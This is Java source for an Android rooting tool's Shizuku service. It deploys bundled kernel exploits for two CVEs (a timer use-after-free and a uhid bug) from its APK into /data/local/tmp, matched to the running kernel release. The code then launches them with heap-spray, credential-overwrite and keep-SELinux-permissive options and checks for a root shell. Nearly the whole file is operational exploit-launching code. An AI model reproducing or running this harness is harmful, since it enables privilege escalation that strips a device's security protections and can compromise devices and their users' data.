package df.root;

import android.system.Os;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Enumeration;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;

/**
 * Runs in the process Shizuku starts as the shell user (uid 2000, u:r:shell:s0).
 * CVE-2026-98260 needs shell access to tracefs and /data/local/tmp, so the
 * exploit binary and its kernel profile are deployed and launched from here.
 */
public class UserService extends IUserService.Stub {
    private static final String BIN = "/data/local/tmp/dfroot-timer98260";
    private static final String CONF = "/data/local/tmp/dfroot-timer98260.conf";
    private static final String LOG = "/data/local/tmp/dfroot-timer98260.log";
    private static final String UHID_DIR = "/data/local/tmp/cve99491";
    private static final int MAX_OUTPUT = 32 * 1024;

    public UserService() {
    }

    public UserService(android.content.Context context) {
    }

    @Override
    public void destroy() {
        System.exit(0);
    }

    @Override
    public void exit() {
        destroy();
    }

    @Override
    public String install(String apkPath) {
        try {
            cleanupOld();
            String release = shell("uname -r").trim();
            if (release.isEmpty()) {
                return "ERR cannot read kernel release";
            }
            File tmpBin = new File(BIN + ".new");
            File tmpConf = new File(CONF + ".new");
            String pickedConf = null;
            int binBytes = 0;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry binEntry = findEntry(zf, "assets/timer98260");
                if (binEntry == null) {
                    return "ERR assets/timer98260 not found in " + apkPath;
                }
                try (InputStream in = zf.getInputStream(binEntry)) {
                    byte[] data = readAll(in);
                    binBytes = data.length;
                    writeFile(tmpBin, data);
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".timer.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*release\\s*=\\s*\"([^\"]+)\"")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1))) {
                        pickedConf = name;
                        writeFile(tmpConf, data);
                        break;
                    }
                }
            }
            if (pickedConf == null) {
                tmpBin.delete();
                tmpConf.delete();
                return "ERR no TimerUAF profile for release " + release;
            }
            if (!tmpBin.setExecutable(true, false)) {
                return "ERR chmod failed on " + tmpBin;
            }
            moveIntoPlace(tmpBin, BIN);
            moveIntoPlace(tmpConf, CONF);
            new File(LOG).delete();
            return "OK timer98260=" + binBytes + " bytes, release=" + release
                    + ", conf=" + pickedConf + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR install: " + t;
        }
    }

    @Override
    public String runDetached(String args) {
        try {
            if (!new File(BIN).canExecute() || !new File(CONF).isFile()) {
                return "ERR timer98260 or profile not deployed";
            }
            cleanupTemp();
            String cmd = "cd /data/local/tmp && /system/bin/setsid " + BIN
                    + " --conf " + CONF + " " + args
                    + " >" + LOG + " 2>&1 </dev/null &";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            p.waitFor(2, TimeUnit.SECONDS);
            Thread.sleep(500);
            return readLogTail();
        } catch (Throwable t) {
            return "ERR run: " + t;
        }
    }

    @Override
    public String readLogTail() {
        try (FileInputStream in = new FileInputStream(LOG)) {
            long length = in.getChannel().size();
            long start = Math.max(0, length - MAX_OUTPUT);
            long skipped = 0;
            while (skipped < start) {
                long n = in.skip(start - skipped);
                if (n <= 0) break;
                skipped += n;
            }
            return new String(readAll(in), "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    @Override
    public String installUhid(String apkPath) {
        try {
            String release = shell("uname -r").trim();
            if (release.isEmpty()) return "ERR cannot read kernel release";
            File dir = new File(UHID_DIR);
            if (!dir.isDirectory() && !dir.mkdirs()) return "ERR mkdir failed: " + dir;
            new File(dir, "tool").delete();
            new File(dir, "tool.new").delete();
            new File(dir, "late-load.sh").delete();
            new File(dir, "profile.json").delete();
            new File(dir, "profile.json.new").delete();
            File tmpTool = new File(dir, "tool.new");
            File tmpConf = new File(dir, "profile.json.new");
            int toolBytes = 0;
            String picked = null;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry toolEntry = findEntry(zf, "assets/uhid99491/tool");
                ZipEntry scriptEntry = findEntry(zf, "assets/uhid99491/late-load.sh");
                if (toolEntry == null || scriptEntry == null) {
                    return "ERR assets/uhid99491 tool/script missing";
                }
                try (InputStream in = zf.getInputStream(toolEntry)) {
                    byte[] data = readAll(in);
                    toolBytes = data.length;
                    writeFile(tmpTool, data);
                }
                try (InputStream in = zf.getInputStream(scriptEntry)) {
                    writeFile(new File(dir, "late-load.sh"), readAll(in));
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".uhid.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*\"release\"\\s*:\\s*\"([^\"]+)\"")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1))) {
                        picked = name;
                        writeFile(tmpConf, data);
                        break;
                    }
                }
            }
            if (picked == null) {
                tmpTool.delete();
                tmpConf.delete();
                return "ERR no UhidRoot profile for release " + release;
            }
            moveIntoPlace(tmpTool, new File(dir, "tool").getAbsolutePath());
            moveIntoPlace(tmpConf, new File(dir, "profile.json").getAbsolutePath());
            shell("chmod 755 " + UHID_DIR + "/late-load.sh");
            return "OK uhid99491=" + toolBytes + " bytes, release=" + release
                    + ", conf=" + picked + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR installUhid: " + t;
        }
    }

    @Override
    public String runUhid(String managerPackage) {
        try {
            if (managerPackage == null || !managerPackage.matches("[A-Za-z0-9._]+")) {
                return "ERR invalid manager package";
            }
            File dir = new File(UHID_DIR);
            if (!new File(dir, "tool").canExecute() || !new File(dir, "profile.json").isFile()
                    || !new File(dir, "late-load.sh").isFile()) {
                return "ERR UhidRoot files not deployed";
            }
            new File(dir, "late-load.txt").delete();
            new File(dir, "late-load.txt.manager-started").delete();
            new File(dir, "reclaim-calib").delete();
            String cmd = "cd " + UHID_DIR
                    + " && CVE99491_SPRAY_UDP=1 CVE99491_KEEP_PERMISSIVE=1 MGR_PKG='"
                    + managerPackage + "' CVE99491_RUNMETA='ver=dfroot prof=uhid'"
                    + " CVE99491_SHELL_CMD='OUT=" + UHID_DIR + "/late-load.txt sh "
                    + UHID_DIR + "/late-load.sh'"
                    + " timeout 110 ./tool --mode=real_cred --force-fire"
                    + " --spray 4096 --spread 4096 300 --profile ./profile.json"
                    + " --workdir " + UHID_DIR
                    + "; rc=$?; echo TOOL_RC=$rc; echo ---late-load;"
                    + " tail -60 " + UHID_DIR + "/late-load.txt 2>&1; exit $rc";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            String out = new String(readAll(p.getInputStream()), "UTF-8");
            p.waitFor(120, TimeUnit.SECONDS);
            return out;
        } catch (Throwable t) {
            return "ERR runUhid: " + t;
        }
    }

    @Override
    public String suCheck() {
        String out = shell("timeout 4 su -c id 2>&1").trim();
        if (out.contains("uid=0")) return out;
        String fallback = shell("timeout 4 /data/adb/ksu/bin/su -c id 2>&1").trim();
        return fallback.isEmpty() ? out : fallback;
    }

    private static ZipEntry findEntry(ZipFile zf, String wanted) {
        Enumeration<? extends ZipEntry> en = zf.entries();
        while (en.hasMoreElements()) {
            ZipEntry e = en.nextElement();
            if (e.getName().replace('\\', '/').equals(wanted)) return e;
        }
        return null;
    }

    private static void writeFile(File f, byte[] data) throws IOException {
        try (FileOutputStream out = new FileOutputStream(f)) {
            out.write(data);
        }
    }

    private static void moveIntoPlace(File src, String dest) throws Exception {
        Process p = new ProcessBuilder("/system/bin/sh", "-c",
                "chmod 755 " + src.getAbsolutePath() + " && mv -f "
                        + src.getAbsolutePath() + " " + dest).start();
        if (!p.waitFor(5, TimeUnit.SECONDS) || p.exitValue() != 0) {
            throw new IOException("mv failed for " + dest);
        }
    }

    private static void cleanupOld() {
        new File(BIN).delete();
        new File(BIN + ".new").delete();
        new File(CONF).delete();
        new File(CONF + ".new").delete();
        new File(LOG).delete();
    }

    private static void cleanupTemp() {
        new File(BIN + ".new").delete();
        new File(CONF + ".new").delete();
    }

    private String shell(String cmd) {
        try {
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            String text = new String(readAll(p.getInputStream()), "UTF-8");
            p.waitFor(5, TimeUnit.SECONDS);
            return text;
        } catch (Throwable t) {
            return "";
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        for (int n; (n = in.read(buf)) > 0; ) out.write(buf, 0, n);
        return out.toByteArray();
    }
}
